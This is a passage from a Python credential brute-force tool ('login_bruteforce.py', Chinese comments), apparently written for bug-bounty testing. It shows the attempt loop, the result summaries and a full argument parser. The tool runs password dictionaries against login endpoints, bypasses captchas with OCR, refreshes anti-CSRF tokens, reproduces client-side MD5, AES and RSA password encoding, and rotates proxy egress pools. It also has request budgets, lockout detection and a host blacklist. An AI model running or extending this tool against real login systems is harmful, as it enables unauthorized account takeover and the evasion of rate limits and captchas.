            out("[gate] full 分支组合总数 %d > %d（默认上限）。" % (self.combos_total(), FULL_BRANCH_GATE))
            out("       确需执行请加 --confirm-full-branch，且实际次数仍受 --max-requests 硬上限（≤%d）。"
                % MAX_REQUESTS_CEILING)
            sys.exit(EXIT_REJECT)

        # 规则 P3-11 预估闸门：预估总时长超 2 小时直接放弃（收益过低），--confirm-time 显式放行
        triggered, total_requests, estimated_sec = self.estimate_total_time()
        if triggered and estimated_sec > TWO_HOUR_GATE_SEC and not self.args.confirm_time:
            out("[gate] 规则 P3-11 预估闸门：预估总时长超 2 小时 → 直接放弃（收益过低）。")
            out("       预估 total_requests=%d（登录组合 %d + 验证码拉取 %d）/ rate=%.1f rps ≈ %.2f 小时 > 2 小时。"
                % (total_requests, self.combos_total(), total_requests - self.combos_total(),
                   self.rate, estimated_sec / 3600.0))
            out("       建议：缩小字典与组合规模，或改用 spray/budget 分支；确需执行请加 --confirm-time 显式放行。")
            sys.exit(EXIT_REJECT)

        os.makedirs(self.save_dir, exist_ok=True)
        self.banner()
        self.load_state()
        cap = self.cap
        remaining = max(0, cap - self._round_requests_done())
        if self.branch == "budget":
            out("  本轮剩余预算: %d (cap=%d/轮, 本轮已发=%d, 历史累计=%d 不计入本轮；"
                "历史组合由 state 防重发)"
                % (remaining, cap, self.round_requests, self.counters["requests"]))
        else:
            out("  本轮剩余预算: %d (cap=%d, 历史已发=%d)"
                % (remaining, cap, self.counters["requests"]))

        self.setup_client()
        try:
            if self.pre_request_url and not self.refresh_token:
                token = self.fetch_token()
                if token is None:
                    out("[token] 预请求 token 提取失败（{token} 将替换为空串），继续执行")
                else:
                    self.token = token
                    out("[token] 预请求 token 提取成功：%s（全程复用）" % mask_secret(token))
            if self.ocr_mode == "reuse":
                code = self.init_reuse_captcha()
                if not code:
                    out("[captcha] reuse 模式验证码拉取/OCR 失败（重试 %d 次）→ 熔断" % OCR_TRIES_PER_ATTEMPT)
                    summary = self.build_summary("captcha_broken", 0.0)
                    self.emit_summary(summary, EXIT_BREAK)
                    return EXIT_BREAK
                self.fixed_code = code
                out("[captcha] reuse 固定 code=%r（全程复用）" % self.fixed_code)
            elif self.ocr_mode == "none" and self.captcha_url:
                out("[captcha] 警告：提供 --captcha-url 但 --ocr-mode none，验证码将以空值发送")
            elif self.ocr_mode == "none":
                out("[captcha] ocr-mode=none：{captcha} 占位符替换为空串")

            t0 = time.perf_counter()
            judge_stopped = None
            if self.judge_mode in ("diff", "probe"):
                try:
                    baseline_ok = self.collect_judge_baseline()
                except JudgeAbort as abort:
                    baseline_ok = False
                    judge_stopped = abort.stopped
                    out("[judge] 基线阶段触发熔断条件：%s（%s）"
                        % (abort.stopped, abort.detail))
                if not baseline_ok and judge_stopped is None:
                    out("JUDGE-UNDETERMINED（基线不可判别）: %s → 绝不宣称命中，exit %d"
                        % (self.judge_undetermined_reason or "未知原因", EXIT_UNDETERMINED))
                    self.save_state(force=True)
                    undetermined_summary = self.build_summary("judge_undetermined", 0.0)
                    undetermined_summary["judge_undetermined_reason"] = \
                        self.judge_undetermined_reason
                    self.emit_summary(undetermined_summary, EXIT_UNDETERMINED)
                    return EXIT_UNDETERMINED
            stopped = judge_stopped
            requests_at_start = self.counters["requests"]
            if stopped is None:
                try:
                    stopped = self.loop(cap)
                except KeyboardInterrupt:
                    stopped = "interrupted"
                    out("[interrupt] 收到中断信号，已尝试组合已落盘（state 可续跑）")
            elapsed = time.perf_counter() - t0
            self.save_state(force=True)
            verdict = self.resolve_verdict(stopped)
            if verdict == "judge_undetermined":
                out("JUDGE-UNDETERMINED（判定不可用）: %s → 绝不宣称命中，exit %d"
                    % (self.judge_undetermined_reason or "判定通道不可用", EXIT_UNDETERMINED))
            if stopped == "time_budget":
                out("[time-gate] 时间闸触发摘要：本轮已发 %d 请求（历史累计 %d），已完成结果已落盘"
                    "（state=%s / attempts.jsonl / SUCCESS.json 如有命中）"
                    % (self.counters["requests"] - requests_at_start,
                       self.counters["requests"], self.state_file))
            # 增量扩展：diff 判据终态不可判别（全程无一次指纹差异 ⇒ 判据无判别力）
            if self.judge_mode == "diff" and self.counters["hits"] == 0 \
                    and self.judge_compared > 0 and self.judge_diff_count == 0 \
                    and stopped not in ("locked", "banned", "conn_error", "captcha_broken",
                                        "interrupted", "judge_error"):
                out("JUDGE-UNDETERMINED（判定不可判别）：%d 次尝试指纹与基线全同，diff 判据"
                    "无法区分「登录失败」与「同形成功页」 → 绝不宣称命中，exit %d"
                    % (self.judge_compared, EXIT_UNDETERMINED))
                undetermined_summary = self.build_summary(stopped, elapsed)
                undetermined_summary["attempts_this_run"] = \
                    self.counters["requests"] - requests_at_start
                undetermined_summary["verdict"] = "judge_undetermined"
                undetermined_summary["exit_code"] = EXIT_UNDETERMINED
                undetermined_summary["judge_undetermined"] = True
                undetermined_summary["judge_undetermined_reason"] = (
                    "全部尝试指纹与基线一致，diff 判据无判别力")
                self.emit_summary(undetermined_summary, EXIT_UNDETERMINED)
                return EXIT_UNDETERMINED
            exit_code = EXIT_OK if verdict in ("hit", "exhausted", "budget_exhausted",
                                               "time_budget") \
                else (EXIT_UNDETERMINED if verdict == "judge_undetermined" else EXIT_BREAK)
            summary = self.build_summary(stopped, elapsed)
            summary["attempts_this_run"] = self.counters["requests"] - requests_at_start
            self.emit_summary(summary, exit_code)
            return exit_code
        finally:
            if self.client is not None:
                self.client.close()

    def resolve_verdict(self, stopped):
        if self.counters["hits"] > 0:
            return "hit"
        if stopped in ("locked", "banned", "conn_error", "captcha_broken", "interrupted"):
            return stopped
        if stopped == "judge_error":
            return "judge_undetermined"
        if stopped == "time_budget":
            return "time_budget"
        if stopped == "budget_exhausted" or self._round_requests_done() >= self.cap:
            return "budget_exhausted"
        return "exhausted"

    def build_summary(self, stopped, elapsed):
        verdict = self.resolve_verdict(stopped)
        exit_code = EXIT_OK if verdict in ("hit", "exhausted", "budget_exhausted", "time_budget") \
            else (EXIT_UNDETERMINED if verdict == "judge_undetermined" else EXIT_BREAK)
        masked_hits = [dict(item, pwd=mask_secret(item["pwd"])) for item in self.hits_detail]
        summary = {
            "branch": self.branch,
            "url": mask_url_credentials(self.url),
            "attempts": self.counters["requests"],
            "attempts_logged_rows": self.seq,
            "hits": self.counters["hits"],
            "hit": masked_hits[0] if masked_hits else None,
            "hits_detail": masked_hits,
            "locked_users": sorted(self.locked_users),
            "skipped_remain": sorted(self.remain_skipped_users),
            "skipped": {"tried": self.skipped["tried"], "locked": self.skipped["locked"],
                        "remain": self.skipped["remain"]},
            "captcha": {"mode": self.ocr_mode, "pulls": self.counters["captcha_pulls"],
                        "ocr_calls": self.counters["captcha_ocr_calls"],
                        "failed_rows": self.counters["captcha_failed"]},
            "conn_errors": self.counters["conn_errors"],
            "pre_requests": self.counters["pre_requests"],
            "elapsed_sec": round(elapsed, 2),
            "state_file": self.state_file,
            "save_dir": self.save_dir,
            "success_file": self.success_path if self.counters["hits"] else None,
            "budget_cap": self.cap,
            "max_seconds": self.args.max_seconds,
            "time_gate_triggered": stopped == "time_budget",
            "combos_total": self.combos_total(),
            "stop_on_hit": bool(self.args.stop_on_hit),
            "stopped_reason": stopped,
            "verdict": verdict,
            "exit_code": exit_code,
        }
        # 增量扩展：仅在启用对应参数时附加块（未启用时 SUMMARY 键集与扩展前完全一致）
        if self.judge_mode:
            summary["judge"] = {
                "mode": self.judge_mode,
                "baseline_n": self.judge_baseline_n,
                "baseline_user": self.judge_baseline_user
                or (self.userlist[0] if self.userlist else "admin"),
                "baseline_fingerprint": self.judge_baseline_fp,
                "compared": self.judge_compared,
                "diff_count": self.judge_diff_count,
                "probe_url": mask_url_credentials(self.judge_probe_url) or None,
                "probes": self.counters["judge_probes"],
                "probe_errors": self.judge_probe_errors,
            }
        if self.chain_ast is not None:
            summary["chain"] = {"dsl": self.chain_dsl, "name": self.chain_placeholder}
        if self.rsa_key_list:
            summary["rsa"] = {"scheme": "pkcs1v15",
                              "keys": [{"name": name, "path": path}
                                       for name, path in self.rsa_key_list],
                              "refs": sorted(self.rsa_refs)}
        if self.pre_urls:
            summary["pre"] = {"urls": [mask_url_credentials(url) for url in self.pre_urls],
                              "names": [name for name, _re in self.pre_regexes],
                              "pre_requests": self.counters["pre_requests"]}
        if self.captcha_text_re is not None:
            summary["captcha_regex"] = self.captcha_text_re.pattern
        return summary

    def emit_summary(self, summary, exit_code):
        out("==== SUMMARY ====")
        out(json.dumps(summary, ensure_ascii=False, indent=2))
        out("[exit] code=%d verdict=%s" % (exit_code, summary.get("verdict")))

    def run(self):
        if self.args.probe_captcha:
            return self.run_probe()
        if self.args.dry_run:
            return self.run_dry()
        return self.run_attempts()


def build_parser():
    parser = argparse.ArgumentParser(
        prog="login_bruteforce.py",
        description="公益SRC模式登录爆破执行器（P1）：分支预算/停止条件/黑名单全部硬编码，"
                    "调用者只能收紧不能放宽",
        # epilog 用 RawDescriptionHelpFormatter 原样输出，保证链示例不被自动折行截断
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "链 DSL 示例（仅文档示例/自测向量，工具内不针对任何目标特化）：\n"
            "  ztb: md5(concat(md5(concat({user},':PB:',{pass})),':',{captcha},':'))\n"
            "  xb : base64(aes-ecb-pkcs7({chCode}, sha256({pass})))\n"
            "  rsa: rsa-pkcs1v15(rk, sha256({pass}))   # JSEncrypt 口径：PKCS#1 v1.5 → base64\n"
            "       （rk 由 --rsa-key rk=pub.pem 注册；公钥可只给 base64 裸串）\n"
            "  {chCode} 由 --pre + --pre-regex 在每次尝试前抓取；链结果以 {chain} 插入 URL/模板。\n"
            "判定模式退出码：0=完成 1=熔断/异常 2=参数或黑名单拒绝 3=JUDGE-UNDETERMINED。"
        ))
    parser.add_argument("--url", required=True, help="登录接口绝对 http(s) URL")
    parser.add_argument("--branch", required=True, choices=BRANCHES,
                        help="full=全交叉(默认上限300) | spray=每用户≤2密码 | budget=总≤2次")
    parser.add_argument("--data-template", dest="data_template", default="",
                        help='请求体模板，占位符 {user}/{pwd}/{captcha}/{ts}/{ts_ms}/{nonce}/{token}，'
                             '如 "user={user}&pwd={pwd}&code={captcha}"；与 --data-file 互斥')
    parser.add_argument("--data-file", dest="data_file", default="",
                        help="请求体模板从文件读原始内容（支持全部占位符，语义与 --data-template "
                             "完全一致），根治 PowerShell 5.1 向 python 传参剥离内嵌双引号的问题；"
                             "与 --data-template 互斥")
    parser.add_argument("--pwd-transform", dest="pwd_transform", default="none",
                        choices=("none", "b64", "urlenc"),
                        help="作用于 {pwd} 的变换：none=原文 | b64=base64 | urlenc=URL编码"
                             "（另提供独立占位符 {pwd_b64}/{pwd_urlenc}，不受本参数影响）")
    parser.add_argument("--userlist", default=DEFAULT_USERLIST,
                        help="用户名字典（默认指向仓库 workspace/tools/zidian 姓名拼音表）")
    parser.add_argument("--passlist", default=DEFAULT_PASSLIST,
                        help="密码字典（默认指向仓库 workspace/tools/zidian/top3000.txt）")
    parser.add_argument("--method", default="POST",
                        help="HTTP 方法，默认 POST（GET 时模板并入查询串）")
    parser.add_argument("--headers", action="append", default=[],
                        help='额外请求头 "K: V"，可多次')
    parser.add_argument("--headers-file", dest="headers_file", default="",
                        help='请求头 JSON 文件 {"K":"V",...}：先加载文件再应用 --headers，同名后者覆盖')
    parser.add_argument("--cookies", default="", help='Cookie 串 "k=v;k2=v2"')
    parser.add_argument("--captcha-url", dest="captcha_url", default="",
                        help="验证码图片 URL")
    parser.add_argument("--captcha-method", dest="captcha_method", default="GET",
                        choices=("GET", "POST"),
                        help="验证码拉取方法（默认 GET，原行为不变；POST 时配合 "
                             "--captcha-body/--captcha-img-jsonpath 使用）")
    parser.add_argument("--captcha-body", dest="captcha_body", default="",
                        help="POST 验证码请求体模板，支持 {ts}/{ts_ms}/{nonce} 占位符")
    parser.add_argument("--captcha-img-jsonpath", dest="captcha_img_jsonpath", default="",
                        help="POST 验证码且响应为 JSON 时，按点分路径取图片字段（如 data.img）；"
                             "字段为 base64 字符串（可带 data:image/...;base64, 前缀）自动解码"
                             "为图片字节供 OCR；提取失败返回 None 走重试/熔断")
    parser.add_argument("--captcha-field", dest="captcha_field", default="code",
                        help='验证码表单字段名（默认 code；模板缺 {captcha} 且为表单模板时自动追加）')
    parser.add_argument("--ocr-mode", dest="ocr_mode", default="none", choices=OCR_MODES,
                        help="none=不填验证码 | reuse=开头OCR一次全程复用 | ocr=每次尝试现拉现识别")
    parser.add_argument("--probe-captcha", dest="probe_captcha", action="store_true",
                        help="独立探测模式：只拉验证码逐张 OCR 输出 captcha_verdict.json 后退出，"
                             "不发登录请求、不计登录预算")
    parser.add_argument("--probe-count", dest="probe_count", type=int, default=5,
                        help="探测拉取次数（默认 5，硬上限 10）")
    parser.add_argument("--success-regex", dest="success_regex", default="",
                        help="响应体命中判定正则（与 --success-status 同时满足才算命中）")
    parser.add_argument("--success-jsonpath", dest="success_jsonpath", default="",
                        help='JSON 命中判定 "path==value"：点分路径，== 分隔期望值；无 == 时字段'
                             "存在即命中；与 --success-regex 任一命中即可（两者都未提供时按原"
                             "逻辑：status 命中即命中）；响应非 JSON 视为未命中、不报错")
    parser.add_argument("--success-status", dest="success_status", default="200",
                        help="命中状态码，逗号分隔多个（默认 200）")
    parser.add_argument("--fail-regex", dest="fail_regex", default="",
                        help="响应体失败判定正则（优先级高于命中判定，防误报）")
    parser.add_argument("--fail-jsonpath", dest="fail_jsonpath", default="",
                        help='JSON 失败判定 "path==value"（与 --fail-regex 同优先级），'
                             "命中即把 hit 置 False")
    parser.add_argument("--lock-pattern", dest="lock_pattern", default=DEFAULT_LOCK_PATTERN,
                        help="锁定信号正则（默认 \"锁定|locked\"，不区分大小写）")
    parser.add_argument("--remain-pattern", dest="remain_pattern", default=DEFAULT_REMAIN_PATTERN,
                        help='剩余次数正则，需带捕获组（默认 还有(\\d+)次）')
    parser.add_argument("--rate", type=float, default=DEFAULT_RATE,
                        help="本地限速 rps（默认 3）")
    parser.add_argument("--max-requests", dest="max_requests", type=int,
                        default=DEFAULT_MAX_REQUESTS,
                        help="总请求硬预算（默认 300，绝对硬上限 100000）")
    parser.add_argument("--max-seconds", dest="max_seconds", type=float,
                        default=DEFAULT_MAX_SECONDS,
                        help="时间闸（默认 7200s）：本轮运行超过该秒数 → 停止发新请求，"
                             "已完成部分按现有格式落盘，打印「时间闸触发」摘要，"
                             "正常退出（exit 0，SUMMARY.stopped_reason=time_budget）")
    parser.add_argument("--timeout", type=float, default=DEFAULT_TIMEOUT,
                        help="单请求超时秒数（默认 120）")
    parser.add_argument("--proxy", default="", help="代理 URL（与 http_test 语义一致）")
    parser.add_argument("--no-proxy", dest="no_proxy", action="store_true",
                        help="禁用一切代理（含环境变量 trust_env）")
    parser.add_argument("--egress-tier", dest="egress_tier", required=True, choices=EGRESS_TIERS,
                        help="出口档位（必填：档位是意图，无法从环境推断）。B1=本地直连白名单 "
                             "B2=脏池 B3=粘性池 B4=VPS 主 IP B5=封存（本工具禁用）。"
                             "落盘的证据件末行自动写规范自证行 EGRESS tier/src/mode/proxy")
    parser.add_argument("--rate-ledger", dest="rate_ledger", nargs="?", const="", default=None,
                        help="跨进程共享限速账本的 host:port（裸旗标不带值=从 --url 推导）")
    parser.add_argument("--ledger-dir", dest="ledger_dir", default="",
                        help="hostctl 账本目录（默认 <save-dir>/.hostctl）")
    parser.add_argument("--save-dir", dest="save_dir", default=None,
                        help="证据目录（必填；默认值曾指向仓库 <repo>/workspace/evidence/bruteforce，"
                             "与「产物只写本轮工作区」冲突 ⇒ 1.50.0 起必填，传 "
                             "<WORKSPACE_DIR>/evidence/bruteforce）")
    parser.add_argument("--state-file", dest="state_file", default="",
                        help="断点续跑状态 JSON（默认 <save-dir>/state.json）")
    parser.add_argument("--stop-on-hit", dest="stop_on_hit", action="store_true", default=True,
                        help="命中即全局停（默认开启）")
    parser.add_argument("--no-stop-on-hit", dest="stop_on_hit", action="store_false",
                        help="命中后继续（仍记录每次命中并写首个 SUCCESS.json）")
    parser.add_argument("--confirm-full-branch", dest="confirm_full_branch", action="store_true",
                        help="full 分支组合数 >300 时必须显式确认")
    parser.add_argument("--confirm-time", dest="confirm_time", action="store_true",
                        help="规则 P3-11 预估闸门显式放行（预估总时长 >2h 默认直接放弃）")
    parser.add_argument("--dry-run", dest="dry_run", action="store_true",
                        help="0 请求：输出组合总数+预估耗时+前5组样本")
    parser.add_argument("--forbidden-host-file", dest="forbidden_host_file", default="",
                        help="附加黑名单文件（每行 host:port 或 URL 子串，命中即 exit 2）")
    parser.add_argument("--hostctl-path", dest="hostctl_path", default=DEFAULT_HOSTCTL,
                        help="hostctl.py 路径覆盖")
    parser.add_argument("--ocr-tool", dest="ocr_tool", default=DEFAULT_OCR_TOOL,
                        help="ddddocr 启动器路径覆盖（默认 workspace/tools/run_ddddocr.py）")
    parser.add_argument("--pre-request-url", dest="pre_request_url", default="",
                        help="登录前预请求 URL：从响应提取 token 供 {token} 占位符使用；默认"
                             "开头执行一次全程复用，--refresh-token 改为每次登录尝试前重新执行；"
                             "预请求不计入登录请求预算（单独计数 pre_requests 输出在 SUMMARY）")
    parser.add_argument("--token-jsonpath", dest="token_jsonpath", default="",
                        help="从预请求响应 JSON 按点分路径提取 token（与 --token-regex 二选一）")
    parser.add_argument("--token-regex", dest="token_regex", default="",
                        help="从预请求响应按正则提取 token，必须含捕获组（与 --token-jsonpath 二选一）")
    parser.add_argument("--refresh-token", dest="refresh_token", action="store_true",
                        help="每次登录尝试前重新执行预请求刷新 token（默认开头执行一次全程复用）")
    # ---- 增量扩展参数（2026-09-14）：自定义摘要链 / 动态值预取 / 验证码文本化 / 判别性判定 ----
    parser.add_argument("--chain", default="",
                        help="自定义摘要链 DSL（与 --chain-file 二选一），结果以 {chain} 插入 URL 与"
                             "请求体模板；函数 md5/sha256/base64/hex/upper/concat/aes-ecb-pkcs7，"
                             "字面量 'x'/\"x\"，占位符 {user}/{pass}/{captcha}/预取名；"
                             "示例(ztb) md5(concat(md5(concat({user},':PB:',{pass})),':',{captcha},':'))；"
                             "示例(xb) base64(aes-ecb-pkcs7({chCode}, sha256({pass})))；"
                             "RSA: rsa-pkcs1v15(NAME, sha256({pass}))（NAME 由 --rsa-key 注册，"
                             "输出按 base64 文本插入，见文件头「RSA 算子扩展」段）")
    parser.add_argument("--chain-file", dest="chain_file", default="",
                        help="从文件读取链 DSL 原始文本（推荐：绕开 Windows shell 引号地狱）；"
                             "与 --chain 互斥")
    parser.add_argument("--chain-name", dest="chain_name", default=DEFAULT_CHAIN_NAME,
                        help="链结果占位符名（默认 chain → {chain}）")
    parser.add_argument("--rsa-key", dest="rsa_key", action="append", default=[],
                        metavar="NAME=PATH",
                        help="注册 JSEncrypt 公钥供链算子引用（可多次，只需公钥）：NAME 供 "
                             "rsa-pkcs1v15(NAME, data) 使用；PATH 支持 PEM 或只有 base64 裸串"
                             "（自动补 PEM 头尾）；文件缺失/非法 PEM/非 RSA 公钥 ⇒ exit 2 不发包")
    parser.add_argument("--pre", action="append", default=[],
                        help="动态值预取 URL（可多次）：每次尝试前 GET，与登录请求同一 cookie "
                             "会话；需与 --pre-regex 成对使用；不计入登录请求预算")
    parser.add_argument("--pre-regex", dest="pre_regex", action="append", default=[],
                        help='预取取值 "NAME:PATTERN"（可多次），如 '
                             "\"chCode:chCode\\\\s*=\\\\s*'([^']+)'\"；含捕获组取第 1 组，"
                             "否则取整段匹配")
    parser.add_argument("--captcha-regex", dest="captcha_regex", default="",
                        help="验证码为文本响应时按正则取值（含捕获组取第 1 组）；失败按 OCR 失败"
                             "同一口径处理：跳过该组合、不发登录包、不计登录预算")
    parser.add_argument("--captcha-ocr", dest="captcha_ocr", action="store_true",
                        help="显式启用验证码 OCR 路径（等价于 --ocr-mode ocr）；与 --captcha-regex "
                             "同时给出时「先正则、失败再 OCR」")
    parser.add_argument("--judge", default="", choices=("", "diff", "probe", "none"),
                        help="登录成功判定：diff=自动基线指纹比对 | probe=二次判据页 | "
                             "none=只记录永不宣称命中；未给 ⇒ 原判定逻辑。基线不可判别 ⇒ "
                             "打印 JUDGE-UNDETERMINED 并以 exit 3 结束，绝不宣称命中")
    parser.add_argument("--judge-baseline-n", dest="judge_baseline_n", type=int, default=3,
                        help="基线控制请求次数（默认 3，硬上限 10，至少 2）；基线请求计入 "
                             "--max-requests 预算并按 --rate 限速")
    parser.add_argument("--judge-baseline-user", dest="judge_baseline_user", default="",
                        help="基线控制请求所用用户名（默认取 userlist 首个用户）")
    parser.add_argument("--judge-probe", dest="judge_probe", default="",
                        help="--judge probe 的二次判据页 URL（每次尝试后 GET）")
    parser.add_argument("--judge-probe-match", dest="judge_probe_match", default="",
                        help="--judge probe 的判据正则（命中 ⇒ 判成功）")
    parser.add_argument("--dry-run-sample", dest="dry_run_sample", default=DEFAULT_DRY_SAMPLE,
                        help='--dry-run 的链样例 "k=v,k2=v2"（默认 '
                             "user=admin,pass=123456,captcha=0000），如追加 chCode=buk2OtyG5CXeyX9x")
    return parser


def main(argv=None):
    reconfigure_stdio()
    parser = build_parser()
    args = parser.parse_args(argv if argv is not None else sys.argv[1:])

    if args.branch not in BRANCHES:
        fail("--branch 必须是 full|spray|budget")
    if args.rate <= 0:
        fail("--rate 必须 > 0")
    if args.max_requests <= 0:
        fail("--max-requests 必须 > 0")
    if args.max_seconds <= 0:
        fail("--max-seconds 必须 > 0（0 或负数无意义；如需不限时请勿传该参数）")
    if args.data_template and args.data_file:
        fail("--data-template 与 --data-file 互斥，只能提供其一")
    if not args.data_template and not args.data_file:
        fail("必须提供 --data-template 或 --data-file 之一作为请求体模板")
    if args.data_file:
        args.data_template = load_template_file(args.data_file)
    url = (args.url or "").strip()
    if not re.match(r"^https?://", url, re.IGNORECASE):
        fail("--url 必须是绝对 http(s) URL")
    args.url = url
    check_url_safety(url, args.forbidden_host_file)
    if args.ocr_mode not in OCR_MODES:
        fail("--ocr-mode 必须是 none|reuse|ocr")
    if args.ocr_mode in ("reuse", "ocr") and not (args.captcha_url or "").strip():
        fail("--ocr-mode %s 需要同时提供 --captcha-url" % args.ocr_mode)
    if args.probe_captcha and not (args.captcha_url or "").strip():
        fail("--probe-captcha 需要提供 --captcha-url")
    if args.captcha_method == "GET":
        if (args.captcha_body or "").strip():
            out("[warn] --captcha-body 仅对 --captcha-method POST 生效，已忽略")
        if (args.captcha_img_jsonpath or "").strip():
            out("[warn] --captcha-img-jsonpath 仅对 --captcha-method POST 生效，已忽略")
    if args.pre_request_url:
        has_jsonpath = bool((args.token_jsonpath or "").strip())
        has_regex = bool((args.token_regex or "").strip())
        if has_jsonpath and has_regex:
            fail("--token-jsonpath 与 --token-regex 二选一，不能同时提供")
        if not has_jsonpath and not has_regex:
            fail("--pre-request-url 需要 --token-jsonpath 或 --token-regex 之一提取 token")
        if has_regex:
            token_compiled = compile_or_fail(args.token_regex, "--token-regex")
            if token_compiled.groups == 0:
                fail("--token-regex 必须包含至少一个捕获组")
    else:
        if (args.token_jsonpath or "").strip() or (args.token_regex or "").strip():
            fail("--token-jsonpath/--token-regex 需要同时提供 --pre-request-url")
    if args.refresh_token and not (args.pre_request_url or "").strip():
        fail("--refresh-token 需要同时提供 --pre-request-url")

    # ---- 增量扩展参数校验（未使用这些参数时以下分支全部不进入）----
    if args.chain and args.chain_file:
        fail("--chain 与 --chain-file 互斥，只能提供其一")
    if not CHAIN_PLACEHOLDER_RE.match((args.chain_name or "").strip()):
        fail("--chain-name 需为 [A-Za-z_][A-Za-z0-9_]*，得到 %r" % args.chain_name)
    if args.rsa_key:
        try:  # 公钥加载只读本地文件，不发任何请求；失败即 exit 2
            args.rsa_keys, args.rsa_key_list = load_rsa_keys(args.rsa_key)
        except ChainError as exc:
            fail("--rsa-key 加载失败: %s" % exc)
    else:
        args.rsa_keys, args.rsa_key_list = {}, []
    if args.pre and not args.pre_regex:
        fail("--pre 需要同时提供 --pre-regex 提取命名值")
    if args.pre_regex and not args.pre:
        fail("--pre-regex 需要同时提供 --pre")
    for pre_url in (args.pre or []):
        if not re.match(r"^https?://", pre_url.strip(), re.IGNORECASE):
            fail("--pre 需为绝对 http(s) URL: %r" % pre_url)
    if args.captcha_regex and not (args.captcha_url or "").strip():
        fail("--captcha-regex 需要同时提供 --captcha-url")
    if args.captcha_ocr:
        if not (args.captcha_url or "").strip():
            fail("--captcha-ocr 需要同时提供 --captcha-url")
        if args.ocr_mode == "none":
            args.ocr_mode = "ocr"
            out("[captcha] --captcha-ocr 生效 → --ocr-mode 置为 ocr"
                "（OCR 失败跳过该组合、不计登录预算）")
    if args.judge:
        if args.judge_baseline_n < 2:
            fail("--judge-baseline-n 至少为 2（单次控制请求无法判定基线一致性）")
        if args.judge_baseline_n > JUDGE_BASELINE_N_CAP:
            out("[judge] --judge-baseline-n=%d 超过硬上限，收敛为 %d"
                % (args.judge_baseline_n, JUDGE_BASELINE_N_CAP))
            args.judge_baseline_n = JUDGE_BASELINE_N_CAP
    if args.judge == "probe":
        if not (args.judge_probe or "").strip():
            fail("--judge probe 需要 --judge-probe")
        if not (args.judge_probe_match or "").strip():
            fail("--judge probe 需要 --judge-probe-match")
    elif (args.judge_probe or "").strip() or (args.judge_probe_match or "").strip():
        out("[warn] --judge-probe/--judge-probe-match 仅在 --judge probe 下生效，本次已忽略")
    if args.dry_run_sample is None or (args.dry_run_sample or "").strip() == "":
        args.dry_run_sample = DEFAULT_DRY_SAMPLE

    if args.save_dir is None:
        fail("必须显式传 --save-dir <WORKSPACE_DIR>/evidence/bruteforce："
             "默认值曾指向仓库目录（%s），与「产物只写本轮工作区」冲突（1.50.0 起必填）" % DEFAULT_SAVE_DIR)

    runner = Runner(args, need_wordlists=not args.probe_captcha)
    return runner.run()


if __name__ == "__main__":
    sys.exit(main())